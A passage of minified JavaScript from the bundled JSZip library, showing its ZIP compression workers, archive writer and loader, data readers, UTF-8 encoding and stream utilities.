Uint32Array<"u",o=i("pako"),n=i("./utils"),l=i("./stream/GenericWorker"),u=a?"uint8array":"array";function g(c,p){l.call(this,"FlateWorker/"+c),this._pako=null,this._pakoAction=c,this._pakoOptions=p,this.meta={}}r.magic="\b\0",n.inherits(g,l),g.prototype.processChunk=function(c){this.meta=c.meta,this._pako===null&&this._createPako(),this._pako.push(n.transformTo(u,c.data),!1)},g.prototype.flush=function(){l.prototype.flush.call(this),this._pako===null&&this._createPako(),this._pako.push([],!0)},g.prototype.cleanUp=function(){l.prototype.cleanUp.call(this),this._pako=null},g.prototype._createPako=function(){this._pako=new o[this._pakoAction]({raw:!0,level:this._pakoOptions.level||-1});var c=this;this._pako.onData=function(p){c.push({data:p,meta:c.meta})}},r.compressWorker=function(c){return new g("Deflate",c)},r.uncompressWorker=function(){return new g("Inflate",{})}},{"./stream/GenericWorker":28,"./utils":32,pako:38}],8:[function(i,s,r){function a(v,b){var h,m="";for(h=0;h<b;h++)m+=String.fromCharCode(255&v),v>>>=8;return m}function o(v,b,h,m,y,x){var w,I,C=v.file,P=v.compression,M=x!==u.utf8encode,D=n.transformTo("string",x(C.name)),F=n.transformTo("string",u.utf8encode(C.name)),W=C.comment,ee=n.transformTo("string",x(W)),E=n.transformTo("string",u.utf8encode(W)),H=F.length!==C.name.length,d=E.length!==W.length,A="",J="",j="",$=C.dir,U=C.date,ie={crc32:0,compressedSize:0,uncompressedSize:0};b&&!h||(ie.crc32=v.crc32,ie.compressedSize=v.compressedSize,ie.uncompressedSize=v.uncompressedSize);var B=0;b&&(B|=8),M||!H&&!d||(B|=2048);var L=0,te=0;$&&(L|=16),y==="UNIX"?(te=798,L|=(function(V,ge){var re=V;return V||(re=ge?16893:33204),(65535&re)<<16})(C.unixPermissions,$)):(te=20,L|=(function(V){return 63&(V||0)})(C.dosPermissions)),w=U.getUTCHours(),w<<=6,w|=U.getUTCMinutes(),w<<=5,w|=U.getUTCSeconds()/2,I=U.getUTCFullYear()-1980,I<<=4,I|=U.getUTCMonth()+1,I<<=5,I|=U.getUTCDate(),H&&(J=a(1,1)+a(g(D),4)+F,A+="up"+a(J.length,2)+J),d&&(j=a(1,1)+a(g(ee),4)+E,A+="uc"+a(j.length,2)+j);var K="";return K+=`
\0`,K+=a(B,2),K+=P.magic,K+=a(w,2),K+=a(I,2),K+=a(ie.crc32,4),K+=a(ie.compressedSize,4),K+=a(ie.uncompressedSize,4),K+=a(D.length,2),K+=a(A.length,2),{fileRecord:c.LOCAL_FILE_HEADER+K+D+A,dirRecord:c.CENTRAL_FILE_HEADER+a(te,2)+K+a(ee.length,2)+"\0\0\0\0"+a(L,4)+a(m,4)+D+A+ee}}var n=i("../utils"),l=i("../stream/GenericWorker"),u=i("../utf8"),g=i("../crc32"),c=i("../signature");function p(v,b,h,m){l.call(this,"ZipFileWorker"),this.bytesWritten=0,this.zipComment=b,this.zipPlatform=h,this.encodeFileName=m,this.streamFiles=v,this.accumulate=!1,this.contentBuffer=[],this.dirRecords=[],this.currentSourceOffset=0,this.entriesCount=0,this.currentFile=null,this._sources=[]}n.inherits(p,l),p.prototype.push=function(v){var b=v.meta.percent||0,h=this.entriesCount,m=this._sources.length;this.accumulate?this.contentBuffer.push(v):(this.bytesWritten+=v.data.length,l.prototype.push.call(this,{data:v.data,meta:{currentFile:this.currentFile,percent:h?(b+100*(h-m-1))/h:100}}))},p.prototype.openedSource=function(v){this.currentSourceOffset=this.bytesWritten,this.currentFile=v.file.name;var b=this.streamFiles&&!v.file.dir;if(b){var h=o(v,b,!1,this.currentSourceOffset,this.zipPlatform,this.encodeFileName);this.push({data:h.fileRecord,meta:{percent:0}})}else this.accumulate=!0},p.prototype.closedSource=function(v){this.accumulate=!1;var b=this.streamFiles&&!v.file.dir,h=o(v,b,!0,this.currentSourceOffset,this.zipPlatform,this.encodeFileName);if(this.dirRecords.push(h.dirRecord),b)this.push({data:(function(m){return c.DATA_DESCRIPTOR+a(m.crc32,4)+a(m.compressedSize,4)+a(m.uncompressedSize,4)})(v),meta:{percent:100}});else for(this.push({data:h.fileRecord,meta:{percent:0}});this.contentBuffer.length;)this.push(this.contentBuffer.shift());this.currentFile=null},p.prototype.flush=function(){for(var v=this.bytesWritten,b=0;b<this.dirRecords.length;b++)this.push({data:this.dirRecords[b],meta:{percent:100}});var h=this.bytesWritten-v,m=(function(y,x,w,I,C){var P=n.transformTo("string",C(I));return c.CENTRAL_DIRECTORY_END+"\0\0\0\0"+a(y,2)+a(y,2)+a(x,4)+a(w,4)+a(P.length,2)+P})(this.dirRecords.length,h,v,this.zipComment,this.encodeFileName);this.push({data:m,meta:{percent:100}})},p.prototype.prepareNextSource=function(){this.previous=this._sources.shift(),this.openedSource(this.previous.streamInfo),this.isPaused?this.previous.pause():this.previous.resume()},p.prototype.registerPrevious=function(v){this._sources.push(v);var b=this;return v.on("data",function(h){b.processChunk(h)}),v.on("end",function(){b.closedSource(b.previous.streamInfo),b._sources.length?b.prepareNextSource():b.end()}),v.on("error",function(h){b.error(h)}),this},p.prototype.resume=function(){return!!l.prototype.resume.call(this)&&(!this.previous&&this._sources.length?(this.prepareNextSource(),!0):this.previous||this._sources.length||this.generatedError?void 0:(this.end(),!0))},p.prototype.error=function(v){var b=this._sources;if(!l.prototype.error.call(this,v))return!1;for(var h=0;h<b.length;h++)try{b[h].error(v)}catch{}return!0},p.prototype.lock=function(){l.prototype.lock.call(this);for(var v=this._sources,b=0;b<v.length;b++)v[b].lock()},s.exports=p},{"../crc32":4,"../signature":23,"../stream/GenericWorker":28,"../utf8":31,"../utils":32}],9:[function(i,s,r){var a=i("../compressions"),o=i("./ZipFileWorker");r.generateWorker=function(n,l,u){var g=new o(l.streamFiles,u,l.platform,l.encodeFileName),c=0;try{n.forEach(function(p,v){c++;var b=(function(x,w){var I=x||w,C=a[I];if(!C)throw new Error(I+" is not a valid compression method !");return C})(v.options.compression,l.compression),h=v.options.compressionOptions||l.compressionOptions||{},m=v.dir,y=v.date;v._compressWorker(b,h).withStreamInfo("file",{name:p,dir:m,date:y,comment:v.comment||"",unixPermissions:v.unixPermissions,dosPermissions:v.dosPermissions}).pipe(g)}),g.entriesCount=c}catch(p){g.error(p)}return g}},{"../compressions":3,"./ZipFileWorker":8}],10:[function(i,s,r){function a(){if(!(this instanceof a))return new a;if(arguments.length)throw new Error("The constructor with parameters has been removed in JSZip 3.0, please check the upgrade guide.");this.files=Object.create(null),this.comment=null,this.root="",this.clone=function(){var o=new a;for(var n in this)typeof this[n]!="function"&&(o[n]=this[n]);return o}}(a.prototype=i("./object")).loadAsync=i("./load"),a.support=i("./support"),a.defaults=i("./defaults"),a.version="3.10.1",a.loadAsync=function(o,n){return new a().loadAsync(o,n)},a.external=i("./external"),s.exports=a},{"./defaults":5,"./external":6,"./load":11,"./object":15,"./support":30}],11:[function(i,s,r){var a=i("./utils"),o=i("./external"),n=i("./utf8"),l=i("./zipEntries"),u=i("./stream/Crc32Probe"),g=i("./nodejsUtils");function c(p){return new o.Promise(function(v,b){var h=p.decompressed.getContentWorker().pipe(new u);h.on("error",function(m){b(m)}).on("end",function(){h.streamInfo.crc32!==p.decompressed.crc32?b(new Error("Corrupted zip : CRC32 mismatch")):v()}).resume()})}s.exports=function(p,v){var b=this;return v=a.extend(v||{},{base64:!1,checkCRC32:!1,optimizedBinaryString:!1,createFolders:!1,decodeFileName:n.utf8decode}),g.isNode&&g.isStream(p)?o.Promise.reject(new Error("JSZip can't accept a stream when loading a zip file.")):a.prepareContent("the loaded zip file",p,!0,v.optimizedBinaryString,v.base64).then(function(h){var m=new l(v);return m.load(h),m}).then(function(h){var m=[o.Promise.resolve(h)],y=h.files;if(v.checkCRC32)for(var x=0;x<y.length;x++)m.push(c(y[x]));return o.Promise.all(m)}).then(function(h){for(var m=h.shift(),y=m.files,x=0;x<y.length;x++){var w=y[x],I=w.fileNameStr,C=a.resolve(w.fileNameStr);b.file(C,w.decompressed,{binary:!0,optimizedBinaryString:!0,date:w.date,dir:w.dir,comment:w.fileCommentStr.length?w.fileCommentStr:null,unixPermissions:w.unixPermissions,dosPermissions:w.dosPermissions,createFolders:v.createFolders}),w.dir||(b.file(C).unsafeOriginalName=I)}return m.zipComment.length&&(b.comment=m.zipComment),b})}},{"./external":6,"./nodejsUtils":14,"./stream/Crc32Probe":25,"./utf8":31,"./utils":32,"./zipEntries":33}],12:[function(i,s,r){var a=i("../utils"),o=i("../stream/GenericWorker");function n(l,u){o.call(this,"Nodejs stream input adapter for "+l),this._upstreamEnded=!1,this._bindStream(u)}a.inherits(n,o),n.prototype._bindStream=function(l){var u=this;(this._stream=l).pause(),l.on("data",function(g){u.push({data:g,meta:{percent:0}})}).on("error",function(g){u.isPaused?this.generatedError=g:u.error(g)}).on("end",function(){u.isPaused?u._upstreamEnded=!0:u.end()})},n.prototype.pause=function(){return!!o.prototype.pause.call(this)&&(this._stream.pause(),!0)},n.prototype.resume=function(){return!!o.prototype.resume.call(this)&&(this._upstreamEnded?this.end():this._stream.resume(),!0)},s.exports=n},{"../stream/GenericWorker":28,"../utils":32}],13:[function(i,s,r){var a=i("readable-stream").Readable;function o(n,l,u){a.call(this,l),this._helper=n;var g=this;n.on("data",function(c,p){g.push(c)||g._helper.pause(),u&&u(p)}).on("error",function(c){g.emit("error",c)}).on("end",function(){g.push(null)})}i("../utils").inherits(o,a),o.prototype._read=function(){this._helper.resume()},s.exports=o},{"../utils":32,"readable-stream":16}],14:[function(i,s,r){s.exports={isNode:typeof Buffer<"u",newBufferFrom:function(a,o){if(Buffer.from&&Buffer.from!==Uint8Array.from)return Buffer.from(a,o);if(typeof a=="number")throw new Error('The "data" argument must not be a number');return new Buffer(a,o)},allocBuffer:function(a){if(Buffer.alloc)return Buffer.alloc(a);var o=new Buffer(a);return o.fill(0),o},isBuffer:function(a){return Buffer.isBuffer(a)},isStream:function(a){return a&&typeof a.on=="function"&&typeof a.pause=="function"&&typeof a.resume=="function"}}},{}],15:[function(i,s,r){function a(C,P,M){var D,F=n.getTypeOf(P),W=n.extend(M||{},g);W.date=W.date||new Date,W.compression!==null&&(W.compression=W.compression.toUpperCase()),typeof W.unixPermissions=="string"&&(W.unixPermissions=parseInt(W.unixPermissions,8)),W.unixPermissions&&16384&W.unixPermissions&&(W.dir=!0),W.dosPermissions&&16&W.dosPermissions&&(W.dir=!0),W.dir&&(C=y(C)),W.createFolders&&(D=m(C))&&x.call(this,D,!0);var ee=F==="string"&&W.binary===!1&&W.base64===!1;M&&M.binary!==void 0||(W.binary=!ee),(P instanceof c&&P.uncompressedSize===0||W.dir||!P||P.length===0)&&(W.base64=!1,W.binary=!0,P="",W.compression="STORE",F="string");var E=null;E=P instanceof c||P instanceof l?P:b.isNode&&b.isStream(P)?new h(C,P):n.prepareContent(C,P,W.binary,W.optimizedBinaryString,W.base64);var H=new p(C,E,W);this.files[C]=H}var o=i("./utf8"),n=i("./utils"),l=i("./stream/GenericWorker"),u=i("./stream/StreamHelper"),g=i("./defaults"),c=i("./compressedObject"),p=i("./zipObject"),v=i("./generate"),b=i("./nodejsUtils"),h=i("./nodejs/NodejsStreamInputAdapter"),m=function(C){C.slice(-1)==="/"&&(C=C.substring(0,C.length-1));var P=C.lastIndexOf("/");return 0<P?C.substring(0,P):""},y=function(C){return C.slice(-1)!=="/"&&(C+="/"),C},x=function(C,P){return P=P!==void 0?P:g.createFolders,C=y(C),this.files[C]||a.call(this,C,null,{dir:!0,createFolders:P}),this.files[C]};function w(C){return Object.prototype.toString.call(C)==="[object RegExp]"}var I={load:function(){throw new Error("This method has been removed in JSZip 3.0, please check the upgrade guide.")},forEach:function(C){var P,M,D;for(P in this.files)D=this.files[P],(M=P.slice(this.root.length,P.length))&&P.slice(0,this.root.length)===this.root&&C(M,D)},filter:function(C){var P=[];return this.forEach(function(M,D){C(M,D)&&P.push(D)}),P},file:function(C,P,M){if(arguments.length!==1)return C=this.root+C,a.call(this,C,P,M),this;if(w(C)){var D=C;return this.filter(function(W,ee){return!ee.dir&&D.test(W)})}var F=this.files[this.root+C];return F&&!F.dir?F:null},folder:function(C){if(!C)return this;if(w(C))return this.filter(function(F,W){return W.dir&&C.test(F)});var P=this.root+C,M=x.call(this,P),D=this.clone();return D.root=M.name,D},remove:function(C){C=this.root+C;var P=this.files[C];if(P||(C.slice(-1)!=="/"&&(C+="/"),P=this.files[C]),P&&!P.dir)delete this.files[C];else for(var M=this.filter(function(F,W){return W.name.slice(0,C.length)===C}),D=0;D<M.length;D++)delete this.files[M[D].name];return this},generate:function(){throw new Error("This method has been removed in JSZip 3.0, please check the upgrade guide.")},generateInternalStream:function(C){var P,M={};try{if((M=n.extend(C||{},{streamFiles:!1,compression:"STORE",compressionOptions:null,type:"",platform:"DOS",comment:null,mimeType:"application/zip",encodeFileName:o.utf8encode})).type=M.type.toLowerCase(),M.compression=M.compression.toUpperCase(),M.type==="binarystring"&&(M.type="string"),!M.type)throw new Error("No output type specified.");n.checkSupport(M.type),M.platform!=="darwin"&&M.platform!=="freebsd"&&M.platform!=="linux"&&M.platform!=="sunos"||(M.platform="UNIX"),M.platform==="win32"&&(M.platform="DOS");var D=M.comment||this.comment||"";P=v.generateWorker(this,M,D)}catch(F){(P=new l("error")).error(F)}return new u(P,M.type||"string",M.mimeType)},generateAsync:function(C,P){return this.generateInternalStream(C).accumulate(P)},generateNodeStream:function(C,P){return(C=C||{}).type||(C.type="nodebuffer"),this.generateInternalStream(C).toNodejsStream(P)}};s.exports=I},{"./compressedObject":2,"./defaults":5,"./generate":9,"./nodejs/NodejsStreamInputAdapter":12,"./nodejsUtils":14,"./stream/GenericWorker":28,"./stream/StreamHelper":29,"./utf8":31,"./utils":32,"./zipObject":35}],16:[function(i,s,r){s.exports=i("stream")},{stream:void 0}],17:[function(i,s,r){var a=i("./DataReader");function o(n){a.call(this,n);for(var l=0;l<this.data.length;l++)n[l]=255&n[l]}i("../utils").inherits(o,a),o.prototype.byteAt=function(n){return this.data[this.zero+n]},o.prototype.lastIndexOfSignature=function(n){for(var l=n.charCodeAt(0),u=n.charCodeAt(1),g=n.charCodeAt(2),c=n.charCodeAt(3),p=this.length-4;0<=p;--p)if(this.data[p]===l&&this.data[p+1]===u&&this.data[p+2]===g&&this.data[p+3]===c)return p-this.zero;return-1},o.prototype.readAndCheckSignature=function(n){var l=n.charCodeAt(0),u=n.charCodeAt(1),g=n.charCodeAt(2),c=n.charCodeAt(3),p=this.readData(4);return l===p[0]&&u===p[1]&&g===p[2]&&c===p[3]},o.prototype.readData=function(n){if(this.checkOffset(n),n===0)return[];var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},s.exports=o},{"../utils":32,"./DataReader":18}],18:[function(i,s,r){var a=i("../utils");function o(n){this.data=n,this.length=n.length,this.index=0,this.zero=0}o.prototype={checkOffset:function(n){this.checkIndex(this.index+n)},checkIndex:function(n){if(this.length<this.zero+n||n<0)throw new Error("End of data reached (data length = "+this.length+", asked index = "+n+"). Corrupted zip ?")},setIndex:function(n){this.checkIndex(n),this.index=n},skip:function(n){this.setIndex(this.index+n)},byteAt:function(){},readInt:function(n){var l,u=0;for(this.checkOffset(n),l=this.index+n-1;l>=this.index;l--)u=(u<<8)+this.byteAt(l);return this.index+=n,u},readString:function(n){return a.transformTo("string",this.readData(n))},readData:function(){},lastIndexOfSignature:function(){},readAndCheckSignature:function(){},readDate:function(){var n=this.readInt(4);return new Date(Date.UTC(1980+(n>>25&127),(n>>21&15)-1,n>>16&31,n>>11&31,n>>5&63,(31&n)<<1))}},s.exports=o},{"../utils":32}],19:[function(i,s,r){var a=i("./Uint8ArrayReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.readData=function(n){this.checkOffset(n);var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},s.exports=o},{"../utils":32,"./Uint8ArrayReader":21}],20:[function(i,s,r){var a=i("./DataReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.byteAt=function(n){return this.data.charCodeAt(this.zero+n)},o.prototype.lastIndexOfSignature=function(n){return this.data.lastIndexOf(n)-this.zero},o.prototype.readAndCheckSignature=function(n){return n===this.readData(4)},o.prototype.readData=function(n){this.checkOffset(n);var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},s.exports=o},{"../utils":32,"./DataReader":18}],21:[function(i,s,r){var a=i("./ArrayReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.readData=function(n){if(this.checkOffset(n),n===0)return new Uint8Array(0);var l=this.data.subarray(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},s.exports=o},{"../utils":32,"./ArrayReader":17}],22:[function(i,s,r){var a=i("../utils"),o=i("../support"),n=i("./ArrayReader"),l=i("./StringReader"),u=i("./NodeBufferReader"),g=i("./Uint8ArrayReader");s.exports=function(c){var p=a.getTypeOf(c);return a.checkSupport(p),p!=="string"||o.uint8array?p==="nodebuffer"?new u(c):o.uint8array?new g(a.transformTo("uint8array",c)):new n(a.transformTo("array",c)):new l(c)}},{"../support":30,"../utils":32,"./ArrayReader":17,"./NodeBufferReader":19,"./StringReader":20,"./Uint8ArrayReader":21}],23:[function(i,s,r){r.LOCAL_FILE_HEADER="PK",r.CENTRAL_FILE_HEADER="PK",r.CENTRAL_DIRECTORY_END="PK",r.ZIP64_CENTRAL_DIRECTORY_LOCATOR="PK\x07",r.ZIP64_CENTRAL_DIRECTORY_END="PK",r.DATA_DESCRIPTOR="PK\x07\b"},{}],24:[function(i,s,r){var a=i("./GenericWorker"),o=i("../utils");function n(l){a.call(this,"ConvertWorker to "+l),this.destType=l}o.inherits(n,a),n.prototype.processChunk=function(l){this.push({data:o.transformTo(this.destType,l.data),meta:l.meta})},s.exports=n},{"../utils":32,"./GenericWorker":28}],25:[function(i,s,r){var a=i("./GenericWorker"),o=i("../crc32");function n(){a.call(this,"Crc32Probe"),this.withStreamInfo("crc32",0)}i("../utils").inherits(n,a),n.prototype.processChunk=function(l){this.streamInfo.crc32=o(l.data,this.streamInfo.crc32||0),this.push(l)},s.exports=n},{"../crc32":4,"../utils":32,"./GenericWorker":28}],26:[function(i,s,r){var a=i("../utils"),o=i("./GenericWorker");function n(l){o.call(this,"DataLengthProbe for "+l),this.propName=l,this.withStreamInfo(l,0)}a.inherits(n,o),n.prototype.processChunk=function(l){if(l){var u=this.streamInfo[this.propName]||0;this.streamInfo[this.propName]=u+l.data.length}o.prototype.processChunk.call(this,l)},s.exports=n},{"../utils":32,"./GenericWorker":28}],27:[function(i,s,r){var a=i("../utils"),o=i("./GenericWorker");function n(l){o.call(this,"DataWorker");var u=this;this.dataIsReady=!1,this.index=0,this.max=0,this.data=null,this.type="",this._tickScheduled=!1,l.then(function(g){u.dataIsReady=!0,u.data=g,u.max=g&&g.length||0,u.type=a.getTypeOf(g),u.isPaused||u._tickAndRepeat()},function(g){u.error(g)})}a.inherits(n,o),n.prototype.cleanUp=function(){o.prototype.cleanUp.call(this),this.data=null},n.prototype.resume=function(){return!!o.prototype.resume.call(this)&&(!this._tickScheduled&&this.dataIsReady&&(this._tickScheduled=!0,a.delay(this._tickAndRepeat,[],this)),!0)},n.prototype._tickAndRepeat=function(){this._tickScheduled=!1,this.isPaused||this.isFinished||(this._tick(),this.isFinished||(a.delay(this._tickAndRepeat,[],this),this._tickScheduled=!0))},n.prototype._tick=function(){if(this.isPaused||this.isFinished)return!1;var l=null,u=Math.min(this.max,this.index+16384);if(this.index>=this.max)return this.end();switch(this.type){case"string":l=this.data.substring(this.index,u);break;case"uint8array":l=this.data.subarray(this.index,u);break;case"array":case"nodebuffer":l=this.data.slice(this.index,u)}return this.index=u,this.push({data:l,meta:{percent:this.max?this.index/this.max*100:0}})},s.exports=n},{"../utils":32,"./GenericWorker":28}],28:[function(i,s,r){function a(o){this.name=o||"default",this.streamInfo={},this.generatedError=null,this.extraStreamInfo={},this.isPaused=!0,this.isFinished=!1,this.isLocked=!1,this._listeners={data:[],end:[],error:[]},this.previous=null}a.prototype={push:function(o){this.emit("data",o)},end:function(){if(this.isFinished)return!1;this.flush();try{this.emit("end"),this.cleanUp(),this.isFinished=!0}catch(o){this.emit("error",o)}return!0},error:function(o){return!this.isFinished&&(this.isPaused?this.generatedError=o:(this.isFinished=!0,this.emit("error",o),this.previous&&this.previous.error(o),this.cleanUp()),!0)},on:function(o,n){return this._listeners[o].push(n),this},cleanUp:function(){this.streamInfo=this.generatedError=this.extraStreamInfo=null,this._listeners=[]},emit:function(o,n){if(this._listeners[o])for(var l=0;l<this._listeners[o].length;l++)this._listeners[o][l].call(this,n)},pipe:function(o){return o.registerPrevious(this)},registerPrevious:function(o){if(this.isLocked)throw new Error("The stream '"+this+"' has already been used.");this.streamInfo=o.streamInfo,this.mergeStreamInfo(),this.previous=o;var n=this;return o.on("data",function(l){n.processChunk(l)}),o.on("end",function(){n.end()}),o.on("error",function(l){n.error(l)}),this},pause:function(){return!this.isPaused&&!this.isFinished&&(this.isPaused=!0,this.previous&&this.previous.pause(),!0)},resume:function(){if(!this.isPaused||this.isFinished)return!1;var o=this.isPaused=!1;return this.generatedError&&(this.error(this.generatedError),o=!0),this.previous&&this.previous.resume(),!o},flush:function(){},processChunk:function(o){this.push(o)},withStreamInfo:function(o,n){return this.extraStreamInfo[o]=n,this.mergeStreamInfo(),this},mergeStreamInfo:function(){for(var o in this.extraStreamInfo)Object.prototype.hasOwnProperty.call(this.extraStreamInfo,o)&&(this.streamInfo[o]=this.extraStreamInfo[o])},lock:function(){if(this.isLocked)throw new Error("The stream '"+this+"' has already been used.");this.isLocked=!0,this.previous&&this.previous.lock()},toString:function(){var o="Worker "+this.name;return this.previous?this.previous+" -> "+o:o}},s.exports=a},{}],29:[function(i,s,r){var a=i("../utils"),o=i("./ConvertWorker"),n=i("./GenericWorker"),l=i("../base64"),u=i("../support"),g=i("../external"),c=null;if(u.nodestream)try{c=i("../nodejs/NodejsStreamOutputAdapter")}catch{}function p(b,h){return new g.Promise(function(m,y){var x=[],w=b._internalType,I=b._outputType,C=b._mimeType;b.on("data",function(P,M){x.push(P),h&&h(M)}).on("error",function(P){x=[],y(P)}).on("end",function(){try{var P=(function(M,D,F){switch(M){case"blob":return a.newBlob(a.transformTo("arraybuffer",D),F);case"base64":return l.encode(D);default:return a.transformTo(M,D)}})(I,(function(M,D){var F,W=0,ee=null,E=0;for(F=0;F<D.length;F++)E+=D[F].length;switch(M){case"string":return D.join("");case"array":return Array.prototype.concat.apply([],D);case"uint8array":for(ee=new Uint8Array(E),F=0;F<D.length;F++)ee.set(D[F],W),W+=D[F].length;return ee;case"nodebuffer":return Buffer.concat(D);default:throw new Error("concat : unsupported type '"+M+"'")}})(w,x),C);m(P)}catch(M){y(M)}x=[]}).resume()})}function v(b,h,m){var y=h;switch(h){case"blob":case"arraybuffer":y="uint8array";break;case"base64":y="string"}try{this._internalType=y,this._outputType=h,this._mimeType=m,a.checkSupport(y),this._worker=b.pipe(new o(y)),b.lock()}catch(x){this._worker=new n("error"),this._worker.error(x)}}v.prototype={accumulate:function(b){return p(this,b)},on:function(b,h){var m=this;return b==="data"?this._worker.on(b,function(y){h.call(m,y.data,y.meta)}):this._worker.on(b,function(){a.delay(h,arguments,m)}),this},resume:function(){return a.delay(this._worker.resume,[],this._worker),this},pause:function(){return this._worker.pause(),this},toNodejsStream:function(b){if(a.checkSupport("nodestream"),this._outputType!=="nodebuffer")throw new Error(this._outputType+" is not supported by this method");return new c(this,{objectMode:this._outputType!=="nodebuffer"},b)}},s.exports=v},{"../base64":1,"../external":6,"../nodejs/NodejsStreamOutputAdapter":13,"../support":30,"../utils":32,"./ConvertWorker":24,"./GenericWorker":28}],30:[function(i,s,r){if(r.base64=!0,r.array=!0,r.string=!0,r.arraybuffer=typeof ArrayBuffer<"u"&&typeof Uint8Array<"u",r.nodebuffer=typeof Buffer<"u",r.uint8array=typeof Uint8Array<"u",typeof ArrayBuffer>"u")r.blob=!1;else{var a=new ArrayBuffer(0);try{r.blob=new Blob([a],{type:"application/zip"}).size===0}catch{try{var o=new(self.BlobBuilder||self.WebKitBlobBuilder||self.MozBlobBuilder||self.MSBlobBuilder);o.append(a),r.blob=o.getBlob("application/zip").size===0}catch{r.blob=!1}}}try{r.nodestream=!!i("readable-stream").Readable}catch{r.nodestream=!1}},{"readable-stream":16}],31:[function(i,s,r){for(var a=i("./utils"),o=i("./support"),n=i("./nodejsUtils"),l=i("./stream/GenericWorker"),u=new Array(256),g=0;g<256;g++)u[g]=252<=g?6:248<=g?5:240<=g?4:224<=g?3:192<=g?2:1;u[254]=u[254]=1;function c(){l.call(this,"utf-8 decode"),this.leftOver=null}function p(){l.call(this,"utf-8 encode")}r.utf8encode=function(v){return o.nodebuffer?n.newBufferFrom(v,"utf-8"):(function(b){var h,m,y,x,w,I=b.length,C=0;for(x=0;x<I;x++)(64512&(m=b.charCodeAt(x)))==55296&&x+1<I&&(64512&(y=b.charCodeAt(x+1)))==56320&&(m=65536+(m-55296<<10)+(y-56320),x++),C+=m<128?1:m<2048?2:m<65536?3:4;for(h=o.uint8array?new Uint8Array(C):new Array(C),x=w=0;w<C;x++)(64512&(m=b.charCodeAt(x)))==55296&&x+1<I&&(64512&(y=b.charCodeAt(x+1)))==56320&&(m=65536+(m-55296<<10)+(y-56320),x++),m<128?h[w++]=m:(m<2048?h[w++]=192|m>>>6:(m<65536?h[w++]=224|m>>>12:(h[w++]=240|m>>>18,h[w++]=128|m>>>12&63),h[w++]=128|m>>>6&63),h[w++]=128|63&m);return h})(v)},r.utf8decode=function(v){return o.nodebuffer?a.transformTo("nodebuffer",v).toString("utf-8"):(function(b){var h,m,y,x,w=b.length,I=new Array(2*w);for(h=m=0;h<w;)if((y=b[h++])<128)I[m++]=y;else if(4<(x=u[y]))I[m++]=65533,h+=x-1;else{for(y&=x===2?31:x===3?15:7;1<x&&h<w;)y=y<<6|63&b[h++],x--;1<x?I[m++]=65533:y<65536?I[m++]=y:(y-=65536,I[m++]=55296|y>>10&1023,I[m++]=56320|1023&y)}return I.length!==m&&(I.subarray?I=I.subarray(0,m):I.length=m),a.applyFromCharCode(I)})(v=a.transformTo(o.uint8array?"uint8array":"array",v))},a.inherits(c,l),c.prototype.processChunk=function(v){var b=a.transformTo(o.uint8array?"uint8array":"array",v.data);if(this.leftOver&&this.leftOver.length){if(o.uint8array){var h=b;(b=new Uint8Array(h.length+this.leftOver.length)).set(this.leftOver,0),b.set(h,this.leftOver.length)}else b=this.leftOver.concat(b);this.leftOver=null}var m=(function(x,w){var I;for((w=w||x.length)>x.length&&(w=x.length),I=w-1;0<=I&&(192&x[I])==128;)I--;return I<0||I===0?w:I+u[x[I]]>w?I:w})(b),y=b;m!==b.length&&(o.uint8array?(y=b.subarray(0,m),this.leftOver=b.subarray(m,b.length)):(y=b.slice(0,m),this.leftOver=b.slice(m,b.length))),this.push({data:r.utf8decode(y),meta:v.meta})},c.prototype.flush=function(){this.leftOver&&this.leftOver.length&&(this.push({data:r.utf8decode(this.leftOver),meta:{}}),this.leftOver=null)},r.Utf8DecodeWorker=c,a.inherits(p,l),p.prototype.processChunk=function(v){this.push({data:r.utf8encode(v.data),meta:v.meta})},r.Utf8EncodeWorker=p},{"./nodejsUtils":14,"./stream/GenericWorker":28,"./support":30,"./utils":32}],32:[function(i,s,r){var a=i("./support"),o=i("./base64"),n=i("./nodejsUtils"),l=i("./external");function u(h){return h}function g(h,m){for(var y=0;y<h.length;++y)m[y]=255&h.charCodeAt(y);return m}i("setimmediate"),r.newBlob=function(h,m){r.checkSupport("blob");try{return new Blob([h],{type:m})}catch{try{var y=new(self.BlobBuilder||self.WebKitBlobBuilder||self.MozBlobBuilder||self.MSBlobBuilder);return y.append(h),y.getBlob(m)}catch{throw new Error("Bug : can't construct the Blob.")}}};var c={stringifyByChunk:function(h,m,y){var x=[],w=0,I=h.length;if(I<=y)return String.fromCharCode.apply(null,h);for(;w<I;)m==="array"||m==="nodebuffer"?x.push(String.fromCharCode.apply(null,h.slice(w,Math.min(w+y,I)))):x.push(String.fromCharCode.apply(null,h.subarray(w,Math.min(w+y,I)))),w+=y;return x.join("")},stringifyByChar:function(h){for(var m="",y=0;y<h.length;y++)m+=String.fromCharCode(h[y]);return m},applyCanBeUsed:{uint8array:(function(){try{return a.uint8array&&String.fromCharCode.apply(null,new Uint8Array(1)).length===1}catch{return!1}})(),nodebuffer:(function(){try{return a.nodebuffer&&String.fromCharCode.apply(null,n.allocBuffer(1)).length===1}catch{return!1}})()}};function p(h){var m=65536,y=r.getTypeOf(h),x=!0;if(y==="uint8array"?x=c.applyCanBeUsed.uint8array:y==="nodebuffer"&&(x=c.applyCanBeUsed.nodebuffer),x)for(;1<m;)try{return c.stringifyByChunk(h,y,m)}catch{m=Math.floor(m/2)}return c.stringifyByChar(h)}function v(h,m){for(var y=0;y<h.length;y++)m[y]=h[y];return m}r.applyFromCharCode=p;var b={};b.string={string:u,array:function(h){return g(h,new Array(h.length))},arraybuffer:function(h){return b.string.uint8array(h).buffer},uint8array:function(h){return g(h,new Uint8Array(h.length))},nodebuffer:function(h){return g(h,n.allocBuffer(h.length))}},b.array={string:p,array:u,arraybuffer:function(h){return new Uint8Array(h).buffer},uint8array:function(h){return new Uint8Array(h)},nodebuffer:function(h){return n.newBufferFrom(h)}},b.arraybuffer={string:function(h){return p(new Uint8Array(h))},array:function(h){return v(new Uint8Array(h),new Array(h.byteLength))},arraybuffer:u,uint8array:function(h){return new Uint8Array(h)},nodebuffer:function(h){return n.newBufferFrom(new Uint8Array(h))}},b.uint8array={string:p,array:function(h){return v(h,new Array(h.length))},arraybuffer:function(h){return 